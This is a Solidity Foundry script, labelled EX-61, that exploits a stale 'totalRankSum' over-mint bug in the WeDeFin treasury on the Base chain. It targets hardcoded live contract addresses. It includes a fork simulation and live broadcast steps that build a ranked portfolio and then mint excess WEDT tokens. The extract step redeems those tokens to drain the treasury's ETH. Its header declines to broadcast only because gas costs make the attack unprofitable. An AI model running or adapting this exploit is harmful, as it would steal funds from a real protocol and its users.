// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

/// Minimal cheatcode interface (no forge-std vendored in this package).
interface Vm {
    function envUint(string calldata name) external view returns (uint256);
    function envOr(string calldata name, uint256 defaultValue) external view returns (uint256);
    function envOr(string calldata name, address defaultValue) external view returns (address);
    function envOr(string calldata name, string calldata defaultValue) external view returns (string memory);
    function envString(string calldata name) external view returns (string memory);
    function startBroadcast(uint256 privateKey) external;
    function stopBroadcast() external;
    function prank(address sender) external;
    function startPrank(address sender) external;
    function stopPrank() external;
    function deal(address who, uint256 newBalance) external;
    function warp(uint256 newTimestamp) external;
    function addr(uint256 privateKey) external view returns (address);
}

interface IERC20X {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IManagerX {
    function totalRankSum() external view returns (uint256);
    function getRankingList() external view returns (address[] memory);
    function getTraderScore(address) external view returns (uint256);
    function getNPoints() external view returns (uint256);
}

interface ITreasuryX is IERC20X {
    function depositRewardFee() external payable;
    function redeem(uint256 amount) external returns (uint256);
    function totalSupply() external view returns (uint256);
}

interface IProFactoryX {
    function createProPortfolio() external;
    function getUserPortfolioAddress(address) external view returns (address);
}

interface IVaultX is IERC20X {
    function owner() external view returns (address);
    function deposit(uint256 assets, address receiver) external returns (uint256);
    function rankMe() external;
    function totalAssets() external view returns (uint256);
}

/// EX-61 — WeDeFin stale `totalRankSum` WEDT over-mint (Base chain 8453).
///
/// VERDICT: NO-GO. The over-mint is live, but the ranked-account path needs a
/// third-party EOA key (top-ranked 0xCe70...45e3). A fresh unprivileged account
/// must make 10 timestamp-separated deposits to obtain a non-zero score; at live
/// Base gas price the setup gas (~20.0M) costs ~$0.1775 vs ~$0.0323-$0.0329 gross,
/// leaving ~-$0.145 net. Do not broadcast.
///
/// Env:
///   PRIVATE_KEY       broadcast only (never needed for DRY_RUN/simulate)
///   ACTION            setup | deposit | rank | extract | simulate
///   ATTACKER_ADDRESS  optional display address; simulate defaults to 0x...BEEF1234
///   DRY_RUN           default 1; run.sh sets 0 for --broadcast
contract EX61WeDefinOvermint {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    address constant MANAGER = 0xd0cEFCeaa5743F8c5232A8BF03CdEfB72dA1310E;
    address constant TREASURY = 0x9b2AE23A9693475f0588E09e814d6977821c1492;
    address constant FACTORY = 0xe68bf377f1F702c92e7104882d73Db7eA94D9b45;
    address constant USDC = 0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913;
    // Base Uniswap V3 USDC/WETH 0.05% pool; only impersonated in local dry-run to
    // fund the simulation attacker with USDC. Never touched in broadcast mode.
    address constant USDC_WHALE = 0xd0b53D9277642d899DF5C87A3966A349A798F224;

    event Planned(uint256 indexed step, uint256 value, string label);

    function run() external {
        require(block.chainid == 8453, "wrong chain: Base 8453 required");
        bool dryRun = vm.envOr("DRY_RUN", uint256(1)) != 0;
        string memory action = vm.envOr("ACTION", string("simulate"));
        if (dryRun) {
            require(_eq(action, "simulate"), "DRY_RUN requires ACTION=simulate");
            _simulate();
            return;
        }
        uint256 pk = vm.envUint("PRIVATE_KEY");
        address attacker = vm.addr(pk);
        require(attacker != address(0), "bad key");
        if (_eq(action, "setup")) _setup(pk, attacker);
        else if (_eq(action, "deposit")) _deposit(pk, attacker);
        else if (_eq(action, "rank")) _rank(pk, attacker);
        else if (_eq(action, "extract")) _extract(pk, attacker);
        else revert("ACTION must be simulate|setup|deposit|rank|extract");
    }

    function _setup(uint256 pk, address attacker) internal {
        address vault = IProFactoryX(FACTORY).getUserPortfolioAddress(attacker);
        require(vault == address(0), "portfolio already exists");
        vm.startBroadcast(pk);
        IProFactoryX(FACTORY).createProPortfolio();
        vault = IProFactoryX(FACTORY).getUserPortfolioAddress(attacker);
        IERC20X(USDC).approve(vault, type(uint256).max);
        IVaultX(vault).deposit(1e6, attacker); // 1 USDC seed
        vm.stopBroadcast();
        emit Planned(1, 1e6, "setup: portfolio + 1 USDC deposit");
    }

    function _deposit(uint256 pk, address attacker) internal {
        address vault = IProFactoryX(FACTORY).getUserPortfolioAddress(attacker);
        require(vault != address(0), "portfolio missing; run ACTION=setup first");
        vm.startBroadcast(pk);
        IVaultX(vault).deposit(100, attacker); // 0.0001 USDC dust point; must be later timestamp
        vm.stopBroadcast();
        emit Planned(2, 100, "deposit: one additional timestamp-separated point");
    }

    function _rank(uint256 pk, address attacker) internal {
        address vault = IProFactoryX(FACTORY).getUserPortfolioAddress(attacker);
        require(vault != address(0), "portfolio missing");
        uint256 n = IManagerX(MANAGER).getNPoints();
        vm.startBroadcast(pk);
        IVaultX(vault).rankMe();
        vm.stopBroadcast();
        emit Planned(3, n, "rank: rankMe() submitted");
    }

    function _extract(uint256 pk, address attacker) internal {
        (uint256 T, uint256 score) = _score(attacker);
        require(score > 0, "attacker not ranked / score zero");
        require(score > T, "attacker score <= stale totalRankSum");
        uint256 bal = TREASURY.balance;
        require(bal > 0, "treasury empty");
        uint256 X = (bal * T) / score; // minted = 0.9*X*score/T = 0.9*bal <= bal
        require(X > 0, "X=0");
        vm.startBroadcast(pk);
        uint256 beforeW = ITreasuryX(TREASURY).balanceOf(attacker);
        ITreasuryX(TREASURY).depositRewardFee{value: X}();
        uint256 minted = ITreasuryX(TREASURY).balanceOf(attacker) - beforeW;
        require(minted > 0, "no WEDT minted");
        ITreasuryX(TREASURY).redeem(minted);
        vm.stopBroadcast();
        emit Planned(4, minted, "extract complete (depositRewardFee then redeem)");
    }

    function _simulate() internal {
        address attacker = vm.envOr("ATTACKER_ADDRESS", address(0xBEEF1234));
        // Fund simulation attacker with 10 USDC from a fork-only whale via prank.
        vm.prank(USDC_WHALE);
        IERC20X(USDC).transfer(attacker, 10e6);

        vm.startPrank(attacker);
        IProFactoryX(FACTORY).createProPortfolio();
        address vault = IProFactoryX(FACTORY).getUserPortfolioAddress(attacker);
        IERC20X(USDC).approve(vault, type(uint256).max);
        IVaultX(vault).deposit(1e6, attacker);
        uint256 n = IManagerX(MANAGER).getNPoints();
        for (uint256 i = 1; i < n; i++) {
            vm.warp(block.timestamp + 10);
            IVaultX(vault).deposit(100, attacker);
        }
        IVaultX(vault).rankMe();
        vm.stopPrank();

        (uint256 T, uint256 score) = _score(attacker);
        require(score > T, "simulated fresh score <= stale totalRankSum");
        uint256 bal = TREASURY.balance;
        uint256 X = (bal * T) / score;
        vm.deal(attacker, attacker.balance + X);
        uint256 beforeEth = attacker.balance;
        uint256 beforeW = ITreasuryX(TREASURY).balanceOf(attacker);
        vm.startPrank(attacker);
        uint256 g0 = gasleft();
        ITreasuryX(TREASURY).depositRewardFee{value: X}();
        uint256 minted = ITreasuryX(TREASURY).balanceOf(attacker) - beforeW;
        ITreasuryX(TREASURY).redeem(minted);
        uint256 gExec = g0 - gasleft();
        vm.stopPrank();
        uint256 gross = attacker.balance - beforeEth;
        emit Planned(10, n, "simulate nPoints");
        emit Planned(11, score, "simulate freshScore");
        emit Planned(12, T, "simulate totalRankSum");
        emit Planned(13, X, "simulate X");
        emit Planned(14, minted, "simulate minted WEDT");
        emit Planned(15, gross, "simulate gross wei");
        emit Planned(16, gExec, "simulate exec gas");
        require(minted > X, "simulation did not over-mint");
        // At live gas price 6,000,000 wei, 20.0M setup gas = 1.2e14 wei > gross.
        require(gross < uint256(20_003_768) * 6_000_000, "expected negative fresh net at live gas");
    }

    function _score(address who) internal view returns (uint256 T, uint256 score) {
        T = IManagerX(MANAGER).totalRankSum();
        score = IManagerX(MANAGER).getTraderScore(who);
    }

    function _eq(string memory a, string memory b) internal pure returns (bool) {
        return keccak256(bytes(a)) == keccak256(bytes(b));
    }
}
